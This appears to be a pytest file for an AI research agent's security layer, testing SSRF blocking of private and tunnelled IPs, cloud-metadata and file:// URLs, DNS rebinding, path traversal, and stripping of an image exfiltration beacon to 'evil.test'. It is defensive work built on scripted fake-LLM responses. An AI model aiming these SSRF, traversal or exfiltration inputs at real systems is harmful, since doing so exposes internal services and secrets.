"""Tests for Phase 1: anti-SSRF IP-pinned fetcher, citation verifier, workflow, and agent."""

from __future__ import annotations

from pathlib import Path
from typing import Any

import httpx
import pytest

from rva.agent import ResearchAgent, StopConditions
from rva.fetcher import (
    QualityGateError,
    SafeFetcher,
    SSRFError,
    quality_gate,
    safe_write_path,
    sanitize_markdown_blocks,
    validate_ip_address,
    validate_url_and_resolve,
)
from rva.llm import LLMResponse, ToolCall, ToolSpec
from rva.schemas import Citation, Finding, ResearchBrief, SourceAnalysis
from rva.verify import strip_external_images, verify_brief
from rva.workflow import run_research_workflow


@pytest.mark.parametrize(
    "bad_ip",
    [
        "127.0.0.1",
        "10.0.0.1",
        "172.16.0.1",
        "192.168.1.1",
        "169.254.169.254",
        "::1",
        "::ffff:127.0.0.1",
        "64:ff9b::7f00:1",  # NAT64 loopback
        "64:ff9b::169.254.169.254",  # NAT64 cloud metadata
        "2002:7f00:0001::",  # 6to4 loopback
        "fe80::1",
        "fc00::1",
    ],
)
def test_ssrf_blocks_non_global_and_tunnel_ips(bad_ip: str) -> None:
    with pytest.raises(SSRFError):
        validate_ip_address(bad_ip)


@pytest.mark.parametrize(
    "bad_url",
    [
        "file:///etc/passwd",
        "gopher://127.0.0.1:70/",
        "http://127.0.0.1/admin",
        "http://169.254.169.254/latest/meta-data/",
        "http://[::1]/",
        "http://[::ffff:127.0.0.1]/",
        "http://[64:ff9b::7f00:1]/",
        "https://example.com:8443/secret",
        "http://localhost/internal",
        "http://user:pass@93.184.216.34/",
    ],
)
def test_ssrf_blocks_bad_urls(bad_url: str) -> None:
    with pytest.raises(SSRFError):
        validate_url_and_resolve(bad_url, resolver=lambda _h, _p: ["93.184.216.34"])


async def test_ssrf_blocks_redirect_to_private_ip() -> None:
    def transport_factory(ip: str, host: str, port: int) -> httpx.AsyncBaseTransport:
        def handler(request: httpx.Request) -> httpx.Response:
            return httpx.Response(302, headers={"Location": "http://169.254.169.254/latest/meta-data/"})

        return httpx.MockTransport(handler)

    fetcher = SafeFetcher(
        resolver=lambda _h, _p: ["93.184.216.34"],
        transport_factory=transport_factory,
    )
    with pytest.raises(SSRFError):
        await fetcher.fetch("https://public.example.com/start")


async def test_ssrf_dns_rebinding_uses_pinned_ip_without_second_lookup() -> None:
    """Fake DNS resolver returns public IP on call 1 and 127.0.0.1 on call 2.

    Because SafeFetcher resolves once and passes the pinned IP directly to the transport,
    DNS is NEVER queried a second time during the connection.
    """
    calls = {"n": 0}
    connected_ips: list[str] = []

    def rebinding_resolver(host: str, port: int) -> list[str]:
        calls["n"] += 1
        return ["93.184.216.34"] if calls["n"] == 1 else ["127.0.0.1"]

    body_html = (
        "<html><head><title>Btrfs Guide</title></head><body>"
        "<h1>Btrfs Compression</h1>"
        "<p>Btrfs supports transparent zstd compression using mount -o compress=zstd:3 "
        "on Linux NVMe filesystems, improving space efficiency and sequential read throughput.</p>"
        "</body></html>"
    )

    def transport_factory(ip: str, host: str, port: int) -> httpx.AsyncBaseTransport:
        connected_ips.append(ip)
        return httpx.MockTransport(
            lambda _req: httpx.Response(200, headers={"Content-Type": "text/html"}, text=body_html)
        )

    fetcher = SafeFetcher(resolver=rebinding_resolver, transport_factory=transport_factory)
    fetched = await fetcher.fetch("https://rebind.example.com/btrfs")
    assert calls["n"] == 1
    assert connected_ips == ["93.184.216.34"]
    assert fetched.pinned_ip == "93.184.216.34"
    assert "compress=zstd:3" in fetched.markdown


def test_path_traversal_and_quality_gate(tmp_path: Path) -> None:
    with pytest.raises(SSRFError):
        safe_write_path(tmp_path, "sources", "../../etc/passwd")

    with pytest.raises(QualityGateError):
        quality_gate("Please enable JavaScript and verify you are a human via captcha.")

    sanitized = sanitize_markdown_blocks("```bash\necho hi\n")
    assert sanitized.rstrip().endswith("```")


class _FakeResearchLLM:
    """Deterministic fake LLM for testing workflow & agent pipelines end-to-end."""

    def __init__(self) -> None:
        self.turn = 0

    def generate_text(self, **kwargs: Any) -> LLMResponse:
        return LLMResponse(text="Partial synthesis completed.", model="fake-llm")

    def generate_structured(self, *, schema, prompt: str, **kwargs: Any):
        if schema is SourceAnalysis:
            quote = "Btrfs supports transparent zstd compression using mount -o compress=zstd:3"
            ref = "docs-example-com-btrfs-guide"
            for line in prompt.splitlines():
                if line.startswith("Source ref:"):
                    ref = line.split(":", 1)[1].strip()
            analysis = SourceAnalysis(
                relevant=True,
                findings=[
                    Finding(
                        claim="Btrfs enables zstd compression with mount -o compress=zstd:3.",
                        citation=Citation(
                            source_ref=ref,
                            section_heading="Btrfs Compression",
                            verbatim_quote=quote,
                        ),
                    )
                ],
                injection_suspected=False,
            )
            return analysis, LLMResponse(text="{}", model="fake-llm")

        if schema is ResearchBrief:
            quote = "Btrfs supports transparent zstd compression using mount -o compress=zstd:3"
            ref = "docs-example-com-btrfs-guide"
            # Extract real source_ref from prompt JSON
            import re

            m = re.search(r'"source_ref":\s*"([^"]+)"', prompt)
            if m:
                ref = m.group(1)
            cit = Citation(source_ref=ref, section_heading="Btrfs Compression", verbatim_quote=quote)
            brief = ResearchBrief(
                question="How to enable Btrfs zstd compression?",
                executive_summary="Use mount -o compress=zstd:3 to enable transparent zstd compression.",
                findings=[Finding(claim="Btrfs supports zstd compression.", citation=cit)],
                caveats=["Tested on Linux NVMe"],
                citations=[cit],
                uncertainties_or_gaps=["Compare zstd level 1 vs 6 on random writes"],
            )
            return brief, LLMResponse(text="{}", model="fake-llm")

        raise AssertionError(f"Unexpected schema {schema}")

    def generate_with_tools(self, *, tools: list[ToolSpec], **kwargs: Any) -> LLMResponse:
        self.turn += 1
        if self.turn == 1:
            return LLMResponse(
                text="",
                tool_calls=[
                    ToolCall(id="c1", name="web_search", arguments={"query": "btrfs zstd"})
                ],
                finish_reason="tool_use",
                model="fake-llm",
            )
        if self.turn == 2:
            return LLMResponse(
                text="",
                tool_calls=[
                    ToolCall(
                        id="c2",
                        name="analyze_url",
                        arguments={"url": "https://docs.example.com/btrfs"},
                    )
                ],
                finish_reason="tool_use",
                model="fake-llm",
            )
        return LLMResponse(
            text="",
            tool_calls=[ToolCall(id="c3", name="finish", arguments={"summary": "Done"})],
            finish_reason="tool_use",
            model="fake-llm",
        )


async def test_workflow_and_agent_end_to_end_with_citation_verification(tmp_path: Path) -> None:
    html = (
        "<html><head><title>Btrfs Guide</title></head><body>"
        "<h1>Btrfs Compression</h1>"
        "<p>Btrfs supports transparent zstd compression using mount -o compress=zstd:3 "
        "on Linux NVMe filesystems, improving space efficiency and read performance significantly.</p>"
        "</body></html>"
    )
    fetcher = SafeFetcher(
        resolver=lambda _h, _p: ["93.184.216.34"],
        transport_factory=lambda _ip, _h, _p: httpx.MockTransport(
            lambda _r: httpx.Response(200, headers={"Content-Type": "text/html"}, text=html)
        ),
    )

    # 1. Deterministic parallel workflow
    wf_res = await run_research_workflow(
        "How to enable Btrfs zstd compression?",
        write_root=tmp_path / "wf",
        llm=_FakeResearchLLM(),
        urls=["https://docs.example.com/btrfs"],
        fetcher=fetcher,
    )
    assert wf_res.brief_path.is_file()
    assert wf_res.verification.passed is True
    assert wf_res.verification.validity_pct == 100.0

    # 2. Autonomous agent loop
    async def fake_search(_q: str, _k: int) -> list[dict[str, str]]:
        return [{"title": "Btrfs Guide", "url": "https://docs.example.com/btrfs", "snippet": "..."}]

    agent = ResearchAgent(
        _FakeResearchLLM(),
        write_root=tmp_path / "ag",
        fetcher=fetcher,
        search_fn=fake_search,
        stop_conditions=StopConditions(max_steps=5),
    )
    brief, sources, run_res = await agent.research("How to enable Btrfs zstd compression?")
    assert run_res.stopped_reason == "finish_tool"
    assert len(sources) == 1
    rep = verify_brief(brief, (tmp_path / "ag") / "sources", allowed_urls={s.final_url for s in sources})
    assert rep.passed is True

    # External image exfiltration beacon defanging
    assert "[external image blocked:" in strip_external_images("![x](https://evil.test/?secret=1)")
